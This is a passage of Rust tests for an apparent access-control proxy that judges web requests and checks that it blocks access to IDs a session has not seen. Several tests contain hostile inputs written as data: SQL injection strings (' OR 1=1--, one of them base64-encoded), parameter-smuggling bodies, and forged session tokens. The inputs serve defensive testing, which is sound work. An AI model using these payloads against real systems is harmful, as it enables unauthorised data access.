        fake.answer_marked(r#""value":"8""#, "DENY", "BENIGN");
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        let body = format!(
            "--b\r\nContent-Disposition: form-data; name=\"note\"\r\n\r\n{}\r\n\
             --b\r\nContent-Disposition: form-data; name=\"patient_id\"\r\n\r\n8\r\n--b--\r\n",
            "A".repeat(600)
        );
        let verdict = judge
            .judge(
                &enforced,
                &RequestFacts {
                    method: "POST",
                    content_type: Some("multipart/mixed; boundary=b"),
                    body: body.as_bytes(),
                    ..get("/api/records", None, Some("alice"), 1_000)
                },
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        let sent = fake.sent();
        assert!(sent.iter().any(|body| {
            sent_values(body).iter().any(|item| {
                item["at"] == "body.patient_id"
                    && item["kind"] == "reference"
                    && item["value"] == "8"
            })
        }));
        for body in &sent {
            let prompt: serde_json::Value = serde_json::from_str(body).expect("the prompt is JSON");
            assert_eq!(prompt["state"]["request"]["truncated"], json!(false));
        }
    }

    #[tokio::test]
    async fn a_form_typed_body_that_is_also_json_sends_its_id_and_the_unseen_id_is_refused() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        fake.answer_marked(r#""value":"8""#, "DENY", "BENIGN");
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        // The body is JSON and a form at once. The origin reads the form, so `patient_id=8` is a
        // field.
        let body = r#"{"a=":"&patient_id=8&b="}"#;
        let verdict = judge
            .judge(
                &enforced,
                &RequestFacts {
                    method: "POST",
                    content_type: Some("application/x-www-form-urlencoded"),
                    body: body.as_bytes(),
                    ..get("/api/records", None, Some("alice"), 1_000)
                },
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        let sent = fake.sent();
        assert!(sent.iter().any(|body| {
            sent_values(body).iter().any(|item| {
                item["at"] == "body.patient_id"
                    && item["kind"] == "reference"
                    && item["value"] == "8"
            })
        }));
        for body in &sent {
            let prompt: serde_json::Value = serde_json::from_str(body).expect("the prompt is JSON");
            assert_eq!(prompt["state"]["request"]["truncated"], json!(false));
        }
    }

    #[tokio::test]
    async fn an_rfc_2231_field_name_sends_its_id_and_the_unseen_id_is_refused() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        fake.answer_marked(r#""value":"8""#, "DENY", "BENIGN");
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        // The name is written as `name*=UTF-8''patient_id`. The origin reads it as `patient_id`, so
        // the 8 is that field's reference, not an input of a field with no name.
        let body =
            "--b\r\nContent-Disposition: form-data; name*=UTF-8''patient_id\r\n\r\n8\r\n--b--\r\n";
        let verdict = judge
            .judge(
                &enforced,
                &RequestFacts {
                    method: "POST",
                    content_type: Some("multipart/form-data; boundary=b"),
                    body: body.as_bytes(),
                    ..get("/api/records", None, Some("alice"), 1_000)
                },
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        let sent = fake.sent();
        assert!(sent.iter().any(|body| {
            sent_values(body).iter().any(|item| {
                item["at"] == "body.patient_id"
                    && item["kind"] == "reference"
                    && item["value"] == "8"
            })
        }));
    }

    #[tokio::test]
    async fn a_base64_field_sends_its_decoded_injection_and_the_request_is_refused() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        fake.answer_marked("OR 1=1", "ALLOW", "ATTACK");
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        // The note is base64 for `' OR 1=1--`. The origin decodes it, so the decoded text is judged too.
        let body = "--b\r\nContent-Disposition: form-data; name=\"note\"\r\n\
            Content-Transfer-Encoding: base64\r\n\r\nJyBPUiAxPTEtLQ==\r\n--b--\r\n";
        let verdict = judge
            .judge(
                &enforced,
                &RequestFacts {
                    method: "POST",
                    content_type: Some("multipart/form-data; boundary=b"),
                    body: body.as_bytes(),
                    ..get("/api/records", None, Some("alice"), 1_000)
                },
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        assert!(fake.sent().iter().any(|body| {
            sent_values(body)
                .iter()
                .any(|item| item["at"] == "body.note" && item["value"] == "' OR 1=1--")
        }));
    }

    #[tokio::test]
    async fn three_hundred_ids_the_session_saw_as_their_own_kind_are_fast_allowed() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let enforced = site(r#","mode":"enforce""#);
        let ids: Vec<String> = (0..300)
            .map(|n| format!(r#"{{"id":"{}"}}"#, 1_000 + n))
            .collect();
        let listing = format!(r#"{{"items":[{}]}}"#, ids.join(","));
        judge.observe(
            &enforced,
            &shown("/api/patients", listing.as_bytes(), "alice"),
        );
        let request_body = format!(r#"{{"items":[{}]}}"#, ids.join(","));
        let verdict = judge
            .judge(
                &enforced,
                &RequestFacts {
                    method: "POST",
                    content_type: Some("application/json"),
                    body: request_body.as_bytes(),
                    ..get("/api/patients", None, Some("alice"), 1_000)
                },
            )
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn a_single_call_record_has_no_batch_fields() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        let verdict = judge
            .judge(
                &enforced,
                &get("/api/search", Some("q=one1x"), Some("alice"), 1_000),
            )
            .await;
        assert_eq!(fake.calls(), 1);
        let json = serde_json::to_value(verdict.record.jev.as_ref().unwrap()).unwrap();
        assert!(json.get("batches").is_none() && json.get("batch").is_none());
        assert!(json.get("left_out").is_none());
    }

    /// A query whose `comment` is `length` characters of `A`, followed by `tail` (already encoded).
    fn long_comment_query(length: usize, tail: &str) -> String {
        format!("comment={}&tail={tail}", "A".repeat(length))
    }

    #[tokio::test]
    async fn a_long_value_past_the_batch_limit_leaves_out_the_rest_and_still_sends_the_short_value()
    {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        fake.answer_marked("OR 1=1", "ALLOW", "ATTACK");
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        let query = long_comment_query(300_000, "%27%20OR%201%3D1--");
        let verdict = judge
            .judge(
                &enforced,
                &get("/api/comments", Some(query.as_str()), Some("alice"), 1_000),
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        // The denial comes from the first batch, where the short value is, so the calls not yet
        // started are never made (docs/02 section 2.5): the first wave ran, and nothing past the cap.
        assert!(
            (JEV_PARALLEL_MAX..=crate::state::JEV_BATCHES_MAX).contains(&fake.calls()),
            "{} calls",
            fake.calls()
        );
        assert!(fake.sent().iter().any(|body| body.contains("OR 1=1")));
    }

    #[tokio::test]
    async fn a_request_judged_in_part_of_its_batches_is_allowed_but_not_cached() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        let query = long_comment_query(300_000, "plain1x");
        let first = judge
            .judge(
                &enforced,
                &get("/api/comments", Some(query.as_str()), Some("alice"), 1_000),
            )
            .await;
        assert!(first.forward);
        assert_eq!(first.record.decision_path, DecisionPath::JevAllow);
        let jev = first.record.jev.as_ref().unwrap();
        assert_eq!(
            jev.batches,
            u16::try_from(crate::state::JEV_BATCHES_MAX).ok()
        );
        assert!(jev.left_out.is_some_and(|left| left > 0));
        let calls = fake.calls();
        let second = judge
            .judge(
                &enforced,
                &get("/api/comments", Some(query.as_str()), Some("alice"), 1_500),
            )
            .await;
        assert!(second.forward);
        assert_eq!(second.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(
            fake.calls(),
            2 * calls,
            "the second request is judged again"
        );
    }

    #[tokio::test]
    async fn a_state_that_cannot_fit_is_refused_with_403_whatever_the_site_allows() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        // A path number of 200 000 digits: Jev must judge its pieces, and 16 batches cannot hold
        // them (docs/02 section 2.4). A survey of many answers is batched instead.
        let path = format!("/api/survey/{}", "7".repeat(200_000));
        let survey = get(&path, None, Some("alice"), 1_000);
        let lenient = site(r#","mode":"enforce","on_jev_unavailable":"allow""#);
        confirm(&judge, &lenient, "alice");
        let verdict = judge.judge(&lenient, &survey).await;
        assert!(!verdict.forward);
        assert_eq!(verdict.refuse_status, 403);
        assert_eq!(verdict.record.outcome, Outcome::Blocked);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevUnavailable);
        assert_eq!(
            verdict
                .record
                .jev
                .as_ref()
                .and_then(|jev| jev.failure.as_deref()),
            Some("JEV_STATE_TOO_LARGE")
        );
        assert_eq!(fake.calls(), 0);
        // Observe mode forwards the same request and notes that it would have been refused.
        let watched = judge
            .judge(&site(r#","on_jev_unavailable":"allow""#), &survey)
            .await;
        assert!(watched.forward);
        assert_eq!(watched.record.outcome, Outcome::WouldBlock);
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn every_piece_of_a_long_path_number_is_judged_as_a_reference() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        let path = format!("/api/patients/{}7", "a".repeat(600));
        let verdict = judge
            .judge(&enforced, &get(&path, None, Some("alice"), 1_000))
            .await;
        let state = verdict
            .record
            .jev
            .as_ref()
            .and_then(|jev| jev.state.clone())
            .unwrap();
        let json: serde_json::Value = serde_json::from_str(&state).unwrap();
        let pieces: Vec<&serde_json::Value> = json["request"]["values"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|item| item.get("part").is_some())
            .collect();
        assert!(pieces.len() >= 2, "{} pieces", pieces.len());
        assert!(pieces.iter().all(|item| item["kind"] == "reference"));
    }

    #[tokio::test]
    async fn requests_without_a_session_may_only_reach_entries() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let enforcing = site(r#","mode":"enforce""#);
        let blocked = judge
            .judge(&enforcing, &get("/api/patients/7", None, None, 0))
            .await;
        assert!(!blocked.forward);
        assert_eq!(blocked.refuse_status, 401);
        assert_eq!(blocked.record.decision_path, DecisionPath::NoSession);
        let entry = judge
            .judge(&enforcing, &get("/api/home", None, None, 0))
            .await;
        assert!(entry.forward);
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn bypassed_paths_are_forwarded_unjudged_and_still_logged() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let verdict = judge
            .judge(
                &site(r#","mode":"enforce""#),
                &get("/static/app.js", Some("v=abcdefghij"), None, 0),
            )
            .await;
        assert!(verdict.forward);
        let record = verdict.record;
        assert_eq!(
            (record.decision_path, record.outcome),
            (DecisionPath::Bypass, Outcome::Allowed)
        );
        assert_eq!(record.trace.bypass.as_deref(), Some("/static/*"));
        assert!(record.jev.is_none());
        assert_eq!(record.query.as_deref(), Some("v=abcdefghij"));
        assert_eq!(fake.calls(), 0);
        assert_eq!(judge.session_count(), 0);
    }

    #[tokio::test]
    async fn a_login_redirect_that_issues_a_cookie_seeds_the_new_session() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site("");
        judge.observe(
            &site,
            &Observation {
                route: None,
                request_id: RID,
                unread: None,
                would_block: false,
                credential: None,
                client: "10.0.0.1",
                location: None,
                issued_credential: Some("fresh"),
                method: "POST",
                path: "/login",
                status: 302,
                content_type: None,
                body: b"",
                now_ms: 1,
                sent: &[],
                typed: &[],
                echo: &[],
                skip_learning: false,
                password: false,
                delivery: Delivery::Answer,
            },
        );
        assert_eq!(judge.session_count(), 1);
        judge.observe(
            &site,
            &Observation {
                route: None,
                request_id: RID,
                unread: None,
                would_block: false,
                credential: Some("other"),
                client: "10.0.0.1",
                location: None,
                issued_credential: None,
                method: "GET",
                path: "/missing",
                status: 302,
                content_type: None,
                body: b"",
                now_ms: 2,
                sent: &[],
                typed: &[],
                echo: &[],
                skip_learning: false,
                password: false,
                delivery: Delivery::Answer,
            },
        );
        assert_eq!(judge.session_count(), 1, "a plain redirect teaches nothing");
    }

    #[tokio::test]
    async fn the_login_response_seeds_the_new_session() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(
            &site,
            &Observation {
                route: None,
                request_id: RID,
                unread: None,
                would_block: false,
                credential: None,
                client: "10.0.0.1",
                location: None,
                issued_credential: Some("fresh"),
                method: "POST",
                path: "/login",
                status: 200,
                content_type: Some("application/json"),
                body: br#"{"user":{"id":"U-0000001"}}"#,
                now_ms: 0,
                sent: &[],
                typed: &[],
                echo: &[],
                skip_learning: false,
                password: false,
                delivery: Delivery::Answer,
            },
        );
        let verdict = judge
            .judge(&site, &get("/api/users/U-0000001", None, Some("fresh"), 1))
            .await;
        assert!(verdict.forward);
        assert_eq!(fake.calls(), 0);
    }

    /// The credential a JSON login issues in its body (docs/01 section 1.7).
    const LOGIN_TOKEN: &str = "eyJhbGciOiJIUzI1NiJ9.session-token";

    /// A sessionless `POST /login` the origin answered with `body`.
    fn json_login<'a>(body: &'a [u8], client: &'a str, now_ms: u64) -> Observation<'a> {
        Observation {
            route: None,
            request_id: RID,
            unread: None,
            would_block: false,
            credential: None,
            client,
            location: None,
            issued_credential: None,
            method: "POST",
            path: "/login",
            status: 200,
            content_type: Some("application/json"),
            body,
            now_ms,
            sent: &[],
            typed: &[],
            echo: &[],
            skip_learning: false,
            password: false,
            delivery: Delivery::Answer,
        }
    }

    /// A site whose `bid` field is the basket, as the juice site declares it.
    fn basket_site() -> SiteSpec {
        site(r#","mode":"enforce","advanced":{"field_kinds":[{"field":"bid","kind":"basket"}]}"#)
    }

    /// The login body of a user whose basket is `bid`.
    fn login_body(token: &str, bid: u32) -> String {
        format!(r#"{{"authentication":{{"token":"{token}","bid":{bid}}}}}"#)
    }

    /// The login body of a user whose basket is `bid` and whose e-mail address, the identity the
    /// login states, is `umail`.
    fn login_with_user(token: &str, bid: u32, umail: &str) -> String {
        format!(r#"{{"authentication":{{"token":"{token}","bid":{bid},"umail":"{umail}"}}}}"#)
    }

    #[tokio::test]
    async fn a_login_response_declares_its_identity_once_its_credential_starts_the_session() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let spec = site(
            r#","mode":"enforce","objects":{
                "classes":[{"id":"account","name":"账号"}],
                "slots":[{"key":"POST /login authentication.umail","class":"account","source":"admin","identity":"user"}]}"#,
        );
        let body = login_with_user(LOGIN_TOKEN, 6, "alice@example.test");
        judge.observe(&spec, &json_login(body.as_bytes(), "10.0.0.1", 0));
        let entry = judge
            .judge(&spec, &get("/api/home", None, Some(LOGIN_TOKEN), 1))
            .await;
        assert!(
            identity_of(&entry.record).is_some_and(|identity| identity.user.is_some()),
            "the user the login stated is the session's user"
        );
        // A credential the login did not issue declares no identity.
        let forged = judge
            .judge(
                &spec,
                &get("/api/home", None, Some("forged-session-token"), 2),
            )
            .await;
        assert_eq!(identity_of(&forged.record), None);
    }

    #[tokio::test]
    async fn a_json_login_gives_the_session_its_credential_starts_the_values_it_returned() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = basket_site();
        let body = login_body(LOGIN_TOKEN, 6);
        let login = judge.observe(&site, &json_login(body.as_bytes(), "10.0.0.1", 0));
        assert_eq!(
            login.pending_values,
            Some(2),
            "the token and the basket id are held"
        );
        // The first request after the login is the entry, and its credential starts the session.
        let entry = judge
            .judge(&site, &get("/api/home", None, Some(LOGIN_TOKEN), 1))
            .await;
        assert!(entry.forward);
        let traced = entry.record.trace.session.expect("the session is traced");
        assert_eq!(traced.login_request_id.as_deref(), Some(RID));
        assert_eq!(traced.login_unbound, None);
        // The user's own basket is known to the session, so it is read without Jev.
        let own = judge
            .judge(&site, &get("/rest/basket/6", None, Some(LOGIN_TOKEN), 2))
            .await;
        assert!(own.forward);
        assert_eq!(own.record.decision_path, DecisionPath::FastAllow);
        // Another basket was never shown to the session: it goes to Jev.
        let other = judge
            .judge(&site, &get("/rest/basket/7", None, Some(LOGIN_TOKEN), 3))
            .await;
        assert!(!other.forward);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn json_login_business_evidence_expires_from_the_login_response() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = SiteSpec::from_value(&json!({
            "name":"desk", "hosts":["desk.test"], "origin":"http://o:1",
            "session":{"header":"Authorization"}, "entries":["POST /login"],
            "mode":"enforce", "business_ai":{"evidence_ttl_minutes":1}
        }))
        .unwrap();
        let token = long_login_token(1);
        let body = json!({"token":token, "orders":[{"id":82_591_037, "canEdit":true}]}).to_string();
        let login = judge.observe(&site, &json_login(body.as_bytes(), "10.0.0.1", 100));
        assert!(login.pending_values.is_some());

        let bearer = format!("Bearer {token}");
        let edit = RequestFacts {
            method: "PATCH",
            content_type: Some("application/json"),
            body: br#"{"title":"new"}"#,
            ..get("/orders/82591037", None, Some(&bearer), 30_100)
        };
        let first = judge.judge(&site, &edit).await;
        assert!(first.forward);
        assert_eq!(first.record.decision_path, DecisionPath::JevAllow);
        let trace = &first.record.trace;
        assert_eq!(
            trace.session.as_ref().unwrap().login_request_id.as_deref(),
            Some(RID)
        );
        let target = &trace.business_ai.as_ref().unwrap().targets[0];
        assert_eq!(target.source.as_deref(), Some(RID));
        assert_eq!(target.origin, "allow");
        let recheck =
            |now| judge.recheck_business(&site, first.bound, edit.credential, edit.request_id, now);
        assert!(recheck(60_099));
        assert!(!recheck(60_100));

        let expired = judge
            .judge(
                &site,
                &RequestFacts {
                    request_id: "req_00000000000000000000000000000003",
                    now_ms: 60_101,
                    ..edit
                },
            )
            .await;
        assert!(!expired.forward);
        assert_eq!(
            expired.record.trace.business_ai.as_ref().unwrap().targets[0].origin,
            "expired"
        );
        let audit = serde_json::to_string(&[first.record, expired.record]).unwrap();
        let wire = fake.sent().join(" ");
        for marker in [token.as_str(), "82591037"] {
            assert!(!audit.contains(marker));
            assert!(!wire.contains(marker));
        }
    }

    #[tokio::test]
    async fn two_logins_from_one_address_keep_their_values_apart() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = basket_site();
        let alice = "alice-session-token-01";
        let bob = "bobs-session-token-002";
        judge.observe(
            &site,
            &json_login(login_body(alice, 6).as_bytes(), "10.0.0.1", 0),
        );
        judge.observe(
            &site,
            &json_login(login_body(bob, 7).as_bytes(), "10.0.0.1", 1),
        );
        judge
            .judge(&site, &get("/api/home", None, Some(alice), 2))
            .await;
        judge
            .judge(&site, &get("/api/home", None, Some(bob), 3))
            .await;
        let alice_own = judge
            .judge(&site, &get("/rest/basket/6", None, Some(alice), 4))
            .await;
        assert_eq!(alice_own.record.decision_path, DecisionPath::FastAllow);
        let alice_other = judge
            .judge(&site, &get("/rest/basket/7", None, Some(alice), 5))
            .await;
        assert!(!alice_other.forward, "bob's basket is not alice's");
        let bob_own = judge
            .judge(&site, &get("/rest/basket/7", None, Some(bob), 6))
            .await;
        assert_eq!(bob_own.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_credential_no_login_issued_takes_no_values_and_says_why() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = basket_site();
        let body = login_body(LOGIN_TOKEN, 6);
        judge.observe(&site, &json_login(body.as_bytes(), "10.0.0.1", 0));
        let forged = judge
            .judge(
                &site,
                &get("/api/home", None, Some("forged-session-token"), 1),
            )
            .await;
        let traced = forged.record.trace.session.expect("the session is traced");
        assert_eq!(traced.login_unbound, Some(LoginUnbound::Unmatched));
        assert_eq!(traced.login_request_id, None);
        // The held login is still there for the credential it issued.
        let own = judge
            .judge(&site, &get("/api/home", None, Some(LOGIN_TOKEN), 2))
            .await;
        assert_eq!(
            own.record
                .trace
                .session
                .and_then(|s| s.login_request_id)
                .as_deref(),
            Some(RID)
        );
    }

    #[tokio::test]
    async fn a_custom_header_credential_is_matched_as_it_is_sent() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = SiteSpec::from_json(
            r#"{"name":"emr","hosts":["emr.test"],"origin":"http://o:1","session":{"header":"X-Session"},
               "entries":["/login","/api/home"],"mode":"enforce"}"#,
        )
        .expect("the test site is valid");
        // The value has a space in it and its first word looks like a scheme. It is not an
        // Authorization header, so the word is part of the credential, not a scheme to cut.
        let token = format!("user-1 {LOGIN_TOKEN}");
        let body = login_body(&token, 6);
        judge.observe(&site, &json_login(body.as_bytes(), "10.0.0.1", 0));
        let verdict = judge
            .judge(&site, &get("/api/home", None, Some(token.as_str()), 1))
            .await;
        let traced = verdict.record.trace.session.expect("the session is traced");
        assert_eq!(traced.login_request_id.as_deref(), Some(RID));
        assert_eq!(traced.login_unbound, None);
    }

    #[tokio::test]
    async fn a_credential_first_seen_on_a_request_that_is_not_an_entry_takes_the_login() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = basket_site();
        let body = login_body(LOGIN_TOKEN, 6);
        judge.observe(&site, &json_login(body.as_bytes(), "10.0.0.1", 0));
        // A login binds on the first request of its credential, whatever its path (docs/01 section 1.7).
        let first = judge
            .judge(&site, &get("/rest/basket/6", None, Some(LOGIN_TOKEN), 1))
            .await;
        let traced = first.record.trace.session.expect("the session is traced");
        assert_eq!(traced.login_request_id.as_deref(), Some(RID));
        assert_eq!(traced.login_unbound, None, "the login was bound");
        // The origin answers that request, and the session the login started keeps the login.
        judge.observe(
            &site,
            &Observation {
                path: "/rest/basket/6",
                body: b"{}",
                ..list_response(LOGIN_TOKEN, 1)
            },
        );
        let entry = judge
            .judge(&site, &get("/api/home", None, Some(LOGIN_TOKEN), 2))
            .await;
        let later = entry.record.trace.session.expect("the session is traced");
        assert_eq!(later.login_request_id.as_deref(), Some(RID));
    }

    #[test]
    fn a_scheme_is_a_token_so_digits_and_symbols_may_be_in_it() {
        assert_eq!(without_scheme("Bearer abc-123"), "abc-123");
        assert_eq!(without_scheme("Token2 abc-123"), "abc-123");
        assert_eq!(without_scheme("Key-v2.0   abc"), "abc");
        assert_eq!(without_scheme("abc-123"), "abc-123", "no scheme, no change");
        assert_eq!(
            without_scheme("a=b c"),
            "a=b c",
            "= is not a token character"
        );
        assert_eq!(
            without_scheme(" abc"),
            " abc",
            "an empty scheme is not a scheme"
        );
    }

    #[tokio::test]
    async fn two_held_logins_issuing_one_credential_take_nothing() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = basket_site();
        let body = login_body(LOGIN_TOKEN, 6);
        judge.observe(&site, &json_login(body.as_bytes(), "10.0.0.1", 0));
        judge.observe(&site, &json_login(body.as_bytes(), "10.0.0.2", 1));
        let verdict = judge
            .judge(&site, &get("/api/home", None, Some(LOGIN_TOKEN), 2))
            .await;
        let traced = verdict.record.trace.session.expect("the session is traced");
        assert_eq!(traced.login_unbound, Some(LoginUnbound::Ambiguous));
        assert_eq!(traced.login_request_id, None);
    }

    #[tokio::test]
    async fn a_login_held_past_its_window_is_expired_for_its_credential() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = basket_site();
        let body = login_body(LOGIN_TOKEN, 6);
        judge.observe(&site, &json_login(body.as_bytes(), "10.0.0.1", 0));
        let late = crate::context::HELD_LOGIN_MS + 1;
        let verdict = judge
            .judge(&site, &get("/api/home", None, Some(LOGIN_TOKEN), late))
            .await;
        let traced = verdict.record.trace.session.expect("the session is traced");
        assert_eq!(traced.login_unbound, Some(LoginUnbound::Expired));
        assert_eq!(traced.login_request_id, None);
    }

    #[tokio::test]
    async fn a_session_that_already_exists_takes_no_login_seen_later() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = basket_site();
        // The origin answers before any login is seen, so the session exists and the login is not taken into it.
        confirm(&judge, &site, LOGIN_TOKEN);
        judge
            .judge(&site, &get("/api/home", None, Some(LOGIN_TOKEN), 0))
            .await;
        let body = login_body(LOGIN_TOKEN, 6);
        judge.observe(&site, &json_login(body.as_bytes(), "10.0.0.1", 1));
        let basket = judge
            .judge(&site, &get("/rest/basket/6", None, Some(LOGIN_TOKEN), 2))
            .await;
        assert!(
            !basket.forward,
            "the login was not taken into the existing session"
        );
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_login_that_echoes_what_it_was_sent_holds_only_what_it_issued() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = basket_site();
        let body = format!(
            r#"{{"authentication":{{"token":"{LOGIN_TOKEN}","bid":6,"umail":"alice@example.test"}}}}"#
        );
        let sent = [judge.key.mac("value", b"alice@example.test")];
        let login = judge.observe(
            &site,
            &Observation {
                sent: &sent,
                ..json_login(body.as_bytes(), "10.0.0.1", 0)
            },
        );
        assert_eq!(
            login.pending_values,
            Some(2),
            "the echoed address is not held"
        );
    }

    #[tokio::test]
    async fn a_bearer_header_credential_is_matched_without_its_scheme() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = SiteSpec::from_json(
            r#"{"name":"emr","hosts":["emr.test"],"origin":"http://o:1","session":{"header":"Authorization"},
               "entries":["/login","/api/home"],"mode":"enforce"}"#,
        )
        .expect("the test site is valid");
        let body = login_body(LOGIN_TOKEN, 6);
        judge.observe(&site, &json_login(body.as_bytes(), "10.0.0.1", 0));
        let bearer = format!("Bearer {LOGIN_TOKEN}");
        let verdict = judge
            .judge(&site, &get("/api/home", None, Some(bearer.as_str()), 1))
            .await;
        let traced = verdict.record.trace.session.expect("the session is traced");
        assert_eq!(traced.login_request_id.as_deref(), Some(RID));
    }

    /// A credential of the length a JWT has (over 128 characters, docs/01 section 1.7): a standard
    /// header and two base64url-looking segments generated from `seed`, about 740 characters in
    /// all. It is built here, so that no real token is kept in the repository.
    fn long_login_token(seed: usize) -> String {
        const BASE64URL: &[u8] =
            b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
        let segment = |offset: usize| -> String {
            (0..350)
                .map(|index| char::from(BASE64URL[(index * 7 + offset) % BASE64URL.len()]))
                .collect()
        };
        format!(
            "eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.{}.{}",
            segment(seed),
            segment(seed + 13)
        )
    }

    #[tokio::test]
    async fn a_json_login_with_a_long_token_binds_its_session() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = basket_site();
        let token = long_login_token(1);
        let login = judge.observe(
            &site,
            &json_login(login_body(&token, 6).as_bytes(), "10.0.0.1", 0),
        );
        assert_eq!(
            login.pending_values,
            Some(2),
            "the long token and the basket id are held"
        );
        let entry = judge
            .judge(&site, &get("/api/home", None, Some(token.as_str()), 1))
            .await;
        assert!(entry.forward);
        let traced = entry.record.trace.session.expect("the session is traced");
        assert_eq!(traced.login_request_id.as_deref(), Some(RID));
        assert_eq!(traced.login_unbound, None);
        // The user's own basket is known to the session, so it is read without Jev.
        let own = judge
            .judge(&site, &get("/rest/basket/6", None, Some(token.as_str()), 2))
            .await;
        assert!(own.forward);
        assert_eq!(own.record.decision_path, DecisionPath::FastAllow);
        // Another basket was never shown to the session: it goes to Jev.
        let other = judge
            .judge(&site, &get("/rest/basket/7", None, Some(token.as_str()), 3))
            .await;
        assert!(!other.forward);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_long_token_is_never_a_seen_value() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = basket_site();
        let token = long_login_token(1);
        judge.observe(
            &site,
            &json_login(login_body(&token, 6).as_bytes(), "10.0.0.1", 0),
        );
        let entry = judge
            .judge(&site, &get("/api/home", None, Some(token.as_str()), 1))
            .await;
        let traced = entry.record.trace.session.expect("the session is traced");
        assert_eq!(
            traced.known_values, 1,
            "only the basket id is a value the session has seen"
        );
    }

    #[tokio::test]
    async fn a_long_token_beside_the_credential_is_held_but_not_learned() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = basket_site();
        let access = long_login_token(1);
        let refresh = long_login_token(2);
        let body =
            format!(r#"{{"authentication":{{"token":"{access}","refresh":"{refresh}","bid":6}}}}"#);
        let login = judge.observe(&site, &json_login(body.as_bytes(), "10.0.0.1", 0));
        assert_eq!(
            login.pending_values,
            Some(3),
            "the access token, the refresh token and the basket id are held"
        );
        let entry = judge
            .judge(&site, &get("/api/home", None, Some(access.as_str()), 1))
            .await;
        let traced = entry.record.trace.session.expect("the session is traced");
        assert_eq!(traced.login_request_id.as_deref(), Some(RID));
        assert_eq!(traced.login_unbound, None);
        assert_eq!(
            traced.known_values, 1,
            "the refresh token is not learned as a value"
        );
    }

    #[tokio::test]
    async fn a_login_whose_only_candidate_is_long_is_still_held() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        // Plain site: no basket declared, and the single-digit id is no candidate at all.
        let site = site(r#","mode":"enforce""#);
        let token = long_login_token(1);
        let login = judge.observe(
            &site,
            &json_login(login_body(&token, 6).as_bytes(), "10.0.0.1", 0),
        );
        assert_eq!(
            login.pending_values,
            Some(2),
            "held although the long token is the only candidate"
        );
        let entry = judge
            .judge(&site, &get("/api/home", None, Some(token.as_str()), 1))
            .await;
        let traced = entry.record.trace.session.expect("the session is traced");
        assert_eq!(traced.login_request_id.as_deref(), Some(RID));
    }

    #[tokio::test]
    async fn a_long_token_the_request_sent_is_not_held() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = basket_site();
        let token = long_login_token(1);
        let body = login_body(&token, 6);
